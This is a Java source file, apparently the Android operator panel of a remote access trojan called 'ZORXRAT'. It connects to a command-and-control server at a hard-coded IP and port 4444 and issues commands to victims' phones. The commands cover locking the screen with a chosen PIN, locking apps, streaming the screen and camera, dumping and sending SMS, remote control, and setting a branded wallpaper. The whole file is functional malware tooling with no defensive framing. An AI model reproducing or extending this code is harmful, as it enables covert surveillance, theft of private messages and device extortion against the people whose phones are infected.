// admin/src/com/zorx/admin/AdminActivity.java — panel dengan input PIN
package com.zorx.admin;

import android.app.Activity;
import android.graphics.*;
import android.os.*;
import android.util.Base64;
import android.view.*;
import android.widget.*;
import java.io.*;
import java.net.*;
import java.util.concurrent.*;
import org.json.*;

public class AdminActivity extends Activity {
    static final String C2_HOST = "192.168.1.100";
    static final int    C2_PORT = 4444;

    Socket sock;
    PrintWriter out;
    BufferedReader in;
    ExecutorService pool = Executors.newCachedThreadPool();
    LinearLayout logView;
    ScrollView logScroll;
    EditText etTo, etBody, etPin, etPkg;
    ImageView preview;
    String face = "back";

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(20, 40, 20, 20);

        TextView title = new TextView(this);
        title.setText("ZORXRAT Admin");
        title.setTextSize(20);
        root.addView(title);

        etPin = new EditText(this); etPin.setHint("PIN untuk lock (4 digit)"); root.addView(etPin);
        etPkg = new EditText(this); etPkg.setHint("Package untuk lock app"); root.addView(etPkg);
        etTo  = new EditText(this); etTo.setHint("SMS number"); root.addView(etTo);
        etBody = new EditText(this); etBody.setHint("SMS body"); root.addView(etBody);

        HorizontalScrollView hsv = new HorizontalScrollView(this);
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        String[] btns = {"LOCK","UNLOCK","LOCKAPP","SCREEN","SMS","CAM","CTRL","WALL","FLASH","FRONT","BACK"};
        for (String t : btns) {
            Button bt = new Button(this);
            bt.setText(t);
            bt.setOnClickListener(v -> onBtn(t));
            row.addView(bt);
        }
        hsv.addView(row);
        root.addView(hsv);

        preview = new ImageView(this);
        preview.setLayoutParams(new LinearLayout.LayoutParams(600, 400));
        root.addView(preview);

        logScroll = new ScrollView(this);
        logScroll.setLayoutParams(new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 400));
        logView = new LinearLayout(this);
        logView.setOrientation(LinearLayout.VERTICAL);
        logScroll.addView(logView);
        root.addView(logScroll);

        setContentView(root);
        pool.submit(this::c2Loop);
    }

    void c2Loop() {
        while (true) {
            try {
                sock = new Socket(C2_HOST, C2_PORT);
                out = new PrintWriter(sock.getOutputStream(), true);
                in = new BufferedReader(new InputStreamReader(sock.getInputStream()));
                out.println(new JSONObject().put("role","admin").put("op","subscribe").toString());
                String line;
                while ((line = in.readLine()) != null) {
                    try { onMsg(new JSONObject(line)); } catch (Exception e) {}
                }
            } catch (Exception e) { sleep(3000); }
        }
    }

    void onMsg(JSONObject m) throws Exception {
        String t = m.optString("type");
        if ("screen_frame".equals(t) || "cam_frame".equals(t)) {
            byte[] b = Base64.decode(m.getString("data"), 0);
            Bitmap bmp = BitmapFactory.decodeByteArray(b, 0, b.length);
            runOnUiThread(() -> preview.setImageBitmap(bmp));
        } else {
            runOnUiThread(() -> addLog(t + ": " + m));
        }
    }

    void addLog(String s) {
        TextView tv = new TextView(this);
        tv.setText(s);
        tv.setTextSize(11);
        logView.addView(tv);
        logScroll.post(() -> logScroll.fullScroll(View.FOCUS_DOWN));
    }

    void onBtn(String t) {
        try {
            JSONObject o = new JSONObject();
            switch (t) {
                case "LOCK":
                    o.put("op","lockscreen");
                    String pin = etPin.getText().toString();
                    if (!pin.isEmpty()) o.put("pin", pin);
                    break;
                case "UNLOCK": o.put("op","unlock"); break;
                case "LOCKAPP": o.put("op","lockapp").put("pkg", etPkg.getText().toString()); break;
                case "SCREEN": o.put("op","screen"); break;
                case "SMS":
                    if (etBody.getText().length()>0) {
                        o.put("op","sms_send");
                        o.put("to", etTo.getText().toString());
                        o.put("body", etBody.getText().toString());
                    } else o.put("op","sms_dump");
                    break;
                case "CAM":   o.put("op","cam").put("face", face).put("sec", 10); break;
                case "CTRL":  o.put("op","control").put("action","home"); break;
                case "WALL":  sendWallpaper(); return;
                case "FLASH": o.put("op","flash").put("on", true); break;
                case "FRONT": face = "front"; addLog("cam -> front"); return;
                case "BACK":  face = "back";  addLog("cam -> back");  return;
            }
            out.println(o.toString());
            addLog(">> " + o.toString());
        } catch (Exception e) { addLog("ERR: " + e); }
    }

    void sendWallpaper() {
        try {
            Bitmap bmp = Bitmap.createBitmap(1080, 1920, Bitmap.Config.ARGB_8888);
            Canvas c = new Canvas(bmp);
            c.drawColor(Color.BLACK);
            Paint p = new Paint(); p.setColor(Color.RED); p.setTextSize(80);
            c.drawText("ZORXRAT", 350, 900, p);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 90, bos);
            JSONObject o = new JSONObject().put("op","wallpaper")
                .put("data", Base64.encodeToString(bos.toByteArray(), 0));
            out.println(o.toString());
            addLog(">> wallpaper sent");
        } catch (Exception e) { addLog("ERR: " + e); }
    }

    void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) {} }
}
